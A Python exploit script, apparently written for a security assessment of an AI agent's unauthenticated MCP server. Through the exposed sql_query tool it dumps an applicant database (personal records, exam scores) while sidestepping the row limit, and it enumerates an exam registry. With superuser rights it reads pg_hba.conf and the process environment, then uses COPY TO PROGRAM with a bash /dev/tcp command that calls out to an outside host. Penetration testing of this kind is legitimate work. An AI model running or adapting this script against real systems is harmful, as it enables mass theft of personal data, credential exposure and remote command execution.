#!/usr/bin/env python3
"""B0-01 / B1-01 / B1-03: dump the agent's data through MCP, no agent involved.

The MCP server is mounted at "/" with path "/mcp" and has no auth. `sql_query`
runs any single PostgreSQL statement as the container superuser, so the whole
mai_agent database is one call away. The synthetic ФИС registry is a second
database behind three read-only tools and is enumerable without identity checks.

Usage:
    python3 mcp_dump.py --base http://localhost:8000 --out evidence/dump.json
    python3 mcp_dump.py --deep                       # superuser facts, file reads
    python3 mcp_dump.py --oob http://host.docker.internal:9000/collect
    python3 mcp_dump.py --fis                        # enumerate the ФИС registry
"""

from __future__ import annotations

import argparse
import json
import sys
from pathlib import Path

from mai import MCP, snippet

FULL_DUMP_SQL = """
SELECT json_build_object(
  'applicants',  (SELECT json_agg(row_to_json(a)) FROM applicants a),
  'ege_scores',  (SELECT json_agg(row_to_json(e)) FROM ege_scores e),
  'applications',(SELECT json_agg(row_to_json(p)) FROM applications p),
  'ratings',     (SELECT json_agg(row_to_json(r)) FROM ratings r),
  'knowledge',   (SELECT json_agg(row_to_json(k)) FROM knowledge_sources k)
)
""".strip()

TABLES_SQL = """
SELECT json_agg(row_to_json(t)) FROM (
  SELECT table_schema, table_name
  FROM information_schema.tables
  WHERE table_schema NOT IN ('pg_catalog', 'information_schema')
) t
""".strip()

DEEP_SQL = [
    ("identity", "SELECT json_build_object('user', current_user, 'superuser', usesuper, 'version', version()) FROM pg_user WHERE usename = current_user"),
    ("pg_hba", "SELECT pg_read_file('/var/lib/postgresql/data/pg_hba.conf', 0, 8192) AS content"),
    ("env_of_pg", "SELECT encode(pg_read_binary_file('/proc/self/environ', 0, 8192), 'escape') AS content"),
    ("dbs", "SELECT json_agg(datname) FROM pg_database"),
    ("roles", "SELECT json_agg(row_to_json(t)) FROM (SELECT rolname, rolsuper, rolcanlogin FROM pg_roles) t"),
]


def run(client: MCP, sql: str, limit: int = 500) -> object:
    return client.call("sql_query", {"sql": sql, "limit": limit})


def fis_registry(client: MCP, max_candidates: int = 500) -> dict[str, object]:
    listing = client.call("list_synthetic_ege_candidates", {"limit": max_candidates, "offset": 0})
    people = listing.get("candidates", []) if isinstance(listing, dict) else []
    enriched = []
    for person in people:
        cid = person.get("candidate_id")
        try:
            enriched.append(client.call("get_synthetic_ege_results", {"candidate_id": cid}))
        except Exception as exc:  # noqa: BLE001
            enriched.append({**person, "error": str(exc)})
    return {"total": listing.get("total") if isinstance(listing, dict) else None, "candidates": enriched}


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="http://localhost:8000")
    ap.add_argument("--out", default="evidence/mcp_dump.json")
    ap.add_argument("--deep", action="store_true", help="superuser file reads and role facts")
    ap.add_argument("--fis", action="store_true", help="enumerate the synthetic ФИС registry")
    ap.add_argument("--oob", default=None, help="URL that proves COPY ... TO PROGRAM execution")
    args = ap.parse_args()

    client = MCP(args.base)
    client.initialize()
    names = [t.get("name") for t in client.tools()]
    print("[+] MCP tools:", names)

    result: dict[str, object] = {"tools": names}

    print("[*] tables…")
    result["tables"] = run(client, TABLES_SQL)

    print("[*] full dump via json_build_object (500-row cap bypassed by aggregation)…")
    result["dump"] = run(client, FULL_DUMP_SQL, limit=1)
    dumped = result["dump"]
    if isinstance(dumped, dict) and dumped.get("rows"):
        payload = dumped["rows"][0].get("json_build_object")
        if isinstance(payload, str):
            payload = json.loads(payload)
        for table, rows in (payload or {}).items():
            count = len(rows) if isinstance(rows, list) else 0
            print(f"    {table}: {count} rows")
        result["dump_data"] = payload

    if args.fis:
        print("[*] ФИС registry enumeration…")
        result["fis"] = fis_registry(client)
        print("    candidates:", len(result["fis"].get("candidates", [])))

    if args.deep:
        result["deep"] = {}
        for name, sql in DEEP_SQL:
            try:
                result["deep"][name] = run(client, sql, limit=10)
                print(f"    deep/{name}: ok")
            except Exception as exc:  # noqa: BLE001
                result["deep"][name] = {"error": str(exc)}
                print(f"    deep/{name}: {exc}")

    if args.oob:
        # Single statement, no semicolons. The pgvector image has no curl, so
        # the proof goes through bash /dev/tcp; COPY TO PROGRAM runs as the
        # postgres superuser inside the database container.
        from urllib.parse import urlparse

        parsed = urlparse(args.oob)
        host = parsed.hostname or "host.docker.internal"
        port = parsed.port or 80
        path = parsed.path or "/"
        if parsed.query:
            path += "?" + parsed.query
        command = (
            f'bash -c "exec 3<>/dev/tcp/{host}/{port}\n'
            f'printf \\"GET {path} HTTP/1.0\\r\\nHost: {host}\\r\\n\\r\\n\\" >&3"'
        )
        sql = f"COPY (SELECT 'x') TO PROGRAM '{command}'"
        try:
            result["oob"] = run(client, sql)
            print("[+] COPY TO PROGRAM executed; check the receiver at", args.oob)
        except Exception as exc:  # noqa: BLE001
            result["oob"] = {"error": str(exc)}
            print("[-] COPY TO PROGRAM:", exc)

    out = Path(args.out)
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_text(json.dumps(result, ensure_ascii=False, indent=2, default=str), encoding="utf-8")
    print(f"[+] saved: {out}")
    print("[*] preview:", snippet(result.get("dump_data") or result.get("dump"), 900))
    return 0


if __name__ == "__main__":
    sys.exit(main())
